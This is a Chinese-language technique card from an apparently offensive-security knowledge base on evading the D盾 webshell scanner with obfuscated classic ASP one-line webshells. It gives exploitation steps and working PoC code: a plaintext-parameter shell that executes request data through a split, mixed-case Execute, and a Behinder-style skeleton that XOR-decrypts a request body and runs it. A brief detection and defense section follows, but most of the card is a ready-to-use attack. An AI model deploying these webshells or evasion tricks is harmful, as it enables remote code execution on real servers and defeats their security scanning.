---
id: web-dotnet-iis-asp-webshell-execute-obfuscation
title: 经典 ASP 木马免杀：请求参数变量中转 + 多脚本块拆分与注释包裹 Execute，绕过 D盾
type: scenario
domain: web
path: web/dotnet/iis
technique: asp-classic-execute-variable-indirection-av-evasion
aliases:
- ASP 一句话免杀
- 经典 ASP 木马免杀
- 变量赋值木马
- Execute 拆分免杀
- D盾 ASP 免杀
tags:
- web
- asp
- iis
- webshell
- av-evasion
- obfuscation
- dshield
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V795
  verified_at: '2026-11-15T01:49:31+08:00'
  notes: 已对照原文与图片核对；变量中转/块拆分/注释包裹与原文一致，D盾扫描0可疑有img04/05佐证；但原文未给出运行时执行验证，注释包裹Execute的可运行性未验证，卡内已注明
---

## 一句话结论

经典 ASP 木马的敏感动作是 Execute/ExecuteGlobal 执行请求数据；先把 request 值存进数组元素，LTrim 转换后赋给另一个变量，再把 Execute 拆到独立脚本块、大小写混写并在文件里塞入正常输出语句，静态查杀看不到「execute request」型连续特征，原文用 D盾扫描 6 个文件报 0 可疑。

## 原理

- 经典 ASP 由 IIS 的 asp.dll 解释，页面内多个 `<% %>` 脚本块按顺序执行，变量共享作用域；`Execute(b)` 在运行时把字符串 b 当 VBScript 源码执行，这就是一句话木马的执行原语。
- 静态查杀规则通常匹配 `execute(request(...))`、`eval request`、`Execute(Request)` 这类连续文本特征。变量中转把「取请求」和「执行」拆成两条独立语句，请求键名可以任意（如 404），文本上不再出现 request 与 execute 相邻的模式。
- 数据流噪声：`dim a(5)` 数组声明、`LTrim` 转换、`response.write("hello")` 正常输出等语句稀释特征；这些语句本身无害，让文件看起来更像普通页面。
- 大小写混写：VBScript 大小写不敏感，`eXecUTe` 与 `Execute` 等价，但能绕过区分大小写的规则。
- 多块拆分：`<% %>` 之外的 HTML 文本由 ASP 引擎跳过，脚本块按顺序解释，变量跨块保留，因此一条逻辑流程可以拆进多个块。
- 注释包裹：原文把 `exEcUTe(b)` 放进 `<% <!-- ... --> %>`。原文只给出 D盾 静态扫描 0 可疑的截图（img 04/05），没有给出运行时执行截图；不同 VBScript/ASP 版本对 HTML 注释包裹的容忍度需实测，若不接受，可改用 `'` 注释或直接依赖前面的块拆分与变量中转。
- 边界：`Option Explicit` 开启时变量必须先 `Dim`；`Execute` 在全局命名空间执行，加密马的解密结果必须拼成合法 VBScript 语句才能执行。

## 触发条件

- 目标 IIS 启用经典 ASP（asp.dll），攻击者能把 .asp 文件落入可解析目录（上传点、写文件原语等）。
- 目标使用基于文本特征的 webshell 查杀（如 D盾），直接上传 `<%eval request("x")%>` 或原始冰蝎 asp 会被拦。
- 攻击者能向 webshell 发送请求参数（明文参数或 Behinder 加密 body）。
- Web 目录对 IIS 进程可写且允许脚本执行。

## 利用步骤

1. 先确认最简一句话被拦截：`<%eval request("x")%>`、`<%execute request("x")%>`。
2. 改写为变量中转 + 多块：声明数组，把 request 值存入元素，LTrim 后赋给执行变量，插入正常输出，最后在独立块内执行。
3. 对加密马（冰蝎 asp）：保留 Session 存 key、Request.BinaryRead、对 key 做 XOR 循环解密，把解密结果交给 Execute，其余结构按上述拆分。
4. 大小写混写、块拆分、必要时注释包裹，然后上传/落盘。
5. 用 D盾扫描确认 0 可疑；再用客户端请求参数验证执行结果。原文只展示静态扫描结果，未展示运行时执行。

## PoC

最简变量中转（明文参数）：

```asp
<%dim a(5)%><%a(0)=request("404")%><%b=LTrim(a(0))%><%response.write("hello")%><%eXecUTe(b)%>
```

Behinder 风格骨架（解密后执行，示意，key 与循环可按客户端配置替换）：

```asp
<%
Response.Write("Welcome")
Dim a(5), k, i, buf, r
k = "3b0c14770e6bd663"
Session("k") = k
buf = Request.BinaryRead(Request.TotalBytes)
For i = 1 To LenB(buf)
  r = r & Chr(AscB(MidB(buf, i, 1)) Xor Asc(Mid(k, (i And 15) + 1, 1)))
Next
a(0) = r
%>
<%
b = LTrim(a(0))
%>
<%
' 执行解密后的 VBScript
exEcUTe(b)
%>
```

## 变体与关联

- 关联：[[web-dotnet-aspx-source-syntax-obfuscation-dshield-evasion]]——aspx 版源文件语法混淆，同一思路在 ASP.NET 解析器上的实现。
- 关联：[[web-generic-file-upload-asp-stager-writer-obfuscated-webshell]]——直接传马被内容检测拦截时，先传中间马写出第二阶段马。
- 变体：`ExecuteGlobal` 代替 `Execute`；待执行字符串用 `Chr()` 与 `&` 拼接动态构造；把执行语句放进 `<script language=vbscript runat=server>` 块。
- 边界：大小写混写只对抗区分大小写的规则；注释包裹的运行时行为需按目标验证。

## 检测与防御

- 检测：用 VBScript 感知的解析器/数据流分析追踪 Request 到变量再到 Execute/ExecuteGlobal/Eval 的流向；先把所有 `<% %>` 块拼接、按大小写不敏感恢复、剥离注释后再做特征匹配。
- 检测：关注 Web 目录新增 .asp、异常 POST 二进制 body（Behinder 类客户端）与固定 key 特征；D盾等工具需升级规则以覆盖变量中转与多块拆分。
- 防御：Web 目录禁止写入脚本；不需要经典 ASP 时移除 asp.dll 映射；IIS 应用池最小权限；上传内容解码/规范化后深度检测；WAF 对 Execute 参数来源做语法级分析。
